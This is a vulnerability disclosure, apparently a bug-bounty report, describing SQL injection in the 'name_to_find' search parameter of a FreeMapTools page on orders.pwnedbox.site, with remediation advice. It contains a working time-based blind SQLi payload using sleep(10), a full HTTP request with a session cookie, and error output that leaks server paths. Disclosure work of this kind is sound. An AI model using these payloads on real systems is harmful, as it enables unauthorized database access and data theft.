## Title
FreeMapTools - Error-Based and Time-Based Blind SQL Injection in Place Search (`name_to_find` GET Parameter)

## Description
**Affected URL:** https://orders.pwnedbox.site/index.php?name_to_find=new+york

A SQL Injection vulnerability exists in the `name_to_find` GET parameter of the **Find Place With Your Name** search endpoint on `orders.pwnedbox.site`. When a user searches for a location, the application interpolates the `name_to_find` parameter directly into a MariaDB `LIKE` query (`SELECT * FROM m...`) inside `/opt/lampp/htdocs/subdomains/orders/index.php` (line `121`) without parameterization or escaping. Appending a single quote (`new york'`) triggers an uncaught `mysqli_sql_exception` syntax error revealing the full filesystem path and query structure, and injecting a time-based blind SQL injection payload (`new+york1'XOR(94102*if(now()=sysdate(),sleep(10),0))XOR'Z`) confirms arbitrary SQL execution by delaying the server response by `10,282` milliseconds (`~10.3` seconds).

## Steps to Reproduce
1. Navigate to `https://orders.pwnedbox.site/`, enter `new york'` into the **Name to find** search field, and click **Search** (or visit `https://orders.pwnedbox.site/index.php?name_to_find=new+york%27`).
2. Observe the uncaught MariaDB syntax error (`mysqli_sql_exception`) returned in the browser, exposing `/opt/lampp/htdocs/subdomains/orders/index.php` on line `121`.
3. Capture the `GET /index.php?name_to_find=...` request in Burp Suite Repeater and replace the `name_to_find` parameter value with a time-based blind SQL injection payload: `GET /index.php?name_to_find=new+york1'XOR(94102%2aif(now()%3dsysdate(),sleep(10),0))XOR'Z HTTP/2`.
4. Send the modified request and observe in the bottom-right status bar of Burp Repeater that the server response takes `10,282 millis` (`cfOrigin;dur=10266` ms) to return, confirming arbitrary SQL execution on the database server.

## POC (Proof of Concept)
**Target Endpoint:** `https://orders.pwnedbox.site/index.php?name_to_find=`

**Error-Based Trigger URL:**
```text
[https://orders.pwnedbox.site/index.php?name_to_find=new+york%27](https://orders.pwnedbox.site/index.php?name_to_find=new+york%27)
```

**Error Output:**
```text
Fatal error: Uncaught mysqli_sql_exception: You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near 'york'%'' at line 1 in /opt/lampp/htdocs/subdomains/orders/index.php:121 Stack trace: #0 /opt/lampp/htdocs/subdomains/orders/index.php(121): mysqli_query(Object(mysqli), 'SELECT * FROM m...') #1 {main} thrown in /opt/lampp/htdocs/subdomains/orders/index.php on line 121
```

**Time-Based Blind SQLi HTTP Request:**
```http
GET /index.php?name_to_find=new+york1'XOR(94102%2aif(now()%3dsysdate(),sleep(10),0))XOR'Z HTTP/2
Host: orders.pwnedbox.site
Cookie: PHPSESSID=9c28361d1d4e10e5a2128b8cbf256437
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Referer: [https://orders.pwnedbox.site/](https://orders.pwnedbox.site/)
```

**Response Timing Confirmation:**
```http
HTTP/2 200 OK
Server-Timing: cfCacheStatus;desc="DYNAMIC"
Server-Timing: cfEdge;dur=9,cfOrigin;dur=10266
```
*(Total response time: `10,282` milliseconds)*

**Visual Evidence:**
- FreeMapTools **Find Place With Your Name** page (`orders.pwnedbox.site`) submitting `new york'` in the **Name to find** input box.
  <img width="512" height="92" alt="image" src="https://github.com/user-attachments/assets/8c1170e2-b1eb-4415-986d-61b5cf57d43b" /><br><br>

- Browser error response showing `Fatal error: Uncaught mysqli_sql_exception` with stack trace at `/opt/lampp/htdocs/subdomains/orders/index.php:121`.
  <img width="512" height="56" alt="image" src="https://github.com/user-attachments/assets/cdf56264-8ab9-4278-8e4e-bdcf4150eaf4" /><br><br>

- Burp Suite Repeater sending `GET /index.php?name_to_find=new+york1'XOR(94102%2aif(now()%3dsysdate(),sleep(10),0))XOR'Z` and recording a `10,282 millis` (`10.3s`) server delay.
  <img width="1915" height="936" alt="image" src="https://github.com/user-attachments/assets/3745cc93-24fe-4d7c-9ccb-2c7f857109ed" /><br>


## Impact
Because untrusted user input in the `name_to_find` search parameter is concatenated directly into backend SQL queries:
- **Unauthorized Database Exfiltration:** Attackers can enumerate and extract all data from the MariaDB database—including user credentials, API keys, subscription records, and internal tables—using `UNION`-based, error-based, or blind SQL injection techniques.
- **Database & Server Compromise:** Depending on database user privileges, attackers can modify or delete database records or leverage file-write primitives (`INTO OUTFILE`) against the web root (`/opt/lampp/htdocs/`).

## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor `/opt/lampp/htdocs/subdomains/orders/index.php` (line `121`) to use `mysqli_prepare()` or PDO prepared statements with bound parameters (`$search = "%" . $name_to_find . "\%"; mysqli_stmt_bind_param($stmt, "s", $search);`) rather than concatenating `$_GET['name_to_find']` directly into the `LIKE` clause.
2. **Escape Wildcard Characters in `LIKE` Queries:** Escape `%` and `_` wildcard characters in user input before binding it to a parameterized `LIKE` statement to prevent wildcard denial-of-service queries.
3. **Disable Verbose Error Reporting in Production:** Set `display_errors = Off` in `php.ini` and catch `mysqli_sql_exception` exceptions gracefully so internal server paths, line numbers, and SQL query fragments are never exposed to users.
